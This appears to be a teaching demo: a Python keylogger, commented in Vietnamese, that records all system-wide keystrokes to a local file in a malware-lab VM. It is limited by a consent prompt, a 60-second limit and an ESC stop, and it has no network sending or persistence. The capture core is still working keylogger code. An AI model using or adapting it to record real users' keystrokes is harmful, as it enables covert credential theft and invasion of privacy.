"""Keylogger demo minh bach, chi trong VM lab, chi go du lieu GIA.
Can YES; console hien; ESC hoac 60 giay de dung; khong mang/persistence.
CHU Y: pynput lang nghe ban phim TOAN HE THONG trong VM, khong chi console nay.
"""

import datetime
from pathlib import Path
import sys
import threading

from pynput import keyboard

LAB_ROOT = Path(r"C:\malware-lab")
DURATION_SECONDS = 60
LOG_FILE = LAB_ROOT / "outputs" / "keylogger" / "keylog_demo.txt"


def confirm_consent() -> bool:
    print("=" * 62)
    print("DEMO KEYLOGGER - CHI TRONG VM LAB, CHI DU LIEU GIA")
    print("Listener ghi phim TOAN HE THONG trong VM, khong chi cua so nay.")
    print("Khong dang nhap tai khoan hoac go thong tin that khi demo dang chay.")
    print(f"ESC hoac {DURATION_SECONDS} giay de dung. Log: {LOG_FILE}")
    print("Khong gui mang, khong an minh, khong tu khoi dong.")
    return input("Go YES de dong y va bat dau: ").strip() == "YES"


def on_press(key):
    # Kiem tra ESC truoc: dung ngay, khong phu thuoc thao tac ghi log thanh cong.
    if key == keyboard.Key.esc:
        return False
    char = getattr(key, "char", None)
    if isinstance(char, str):
        text = char
    else:
        # KeyCode co the co char=None; khong truyen None vao f.write().
        name = getattr(key, "name", None)
        text = f"[{name if name is not None else str(key)}]"
    with LOG_FILE.open("a", encoding="utf-8") as handle:
        handle.write(text)
    sys.stdout.write(".")
    sys.stdout.flush()


def main() -> int:
    if not confirm_consent():
        print("Da huy. Khong tao listener/ghi log cho phien nay.")
        return 0

    listener = None
    watchdog = None
    try:
        root = LAB_ROOT.resolve()
        output = LOG_FILE.resolve()
        if not output.is_relative_to(root):
            raise ValueError("Log phai nam trong thu muc lab")
        output.parent.mkdir(parents=True, exist_ok=True)
        with output.open("a", encoding="utf-8") as handle:
            handle.write(f"\n--- Phien DEMO: {datetime.datetime.now().isoformat()} ---\n")
        listener = keyboard.Listener(on_press=on_press)
        watchdog = threading.Timer(DURATION_SECONDS, listener.stop)
        watchdog.daemon = True
        print("[!] DANG GHI DEMO. ESC / Ctrl+C / het thoi gian de dung.")
        listener.start()
        watchdog.start()
        listener.join()  # Loi callback duoc truyen ve day de bao that bai.
        print(f"\nDa dung listener. Log: {output}")
        return 0
    except KeyboardInterrupt:
        print("\nDa yeu cau dung bang Ctrl+C.")
        return 130
    except Exception as error:
        print(f"\n[LOI] Demo khong hoan tat binh thuong: {error}", file=sys.stderr)
        return 1
    finally:
        if watchdog is not None:
            watchdog.cancel()
        if listener is not None:
            listener.stop()


if __name__ == "__main__":
    sys.exit(main())
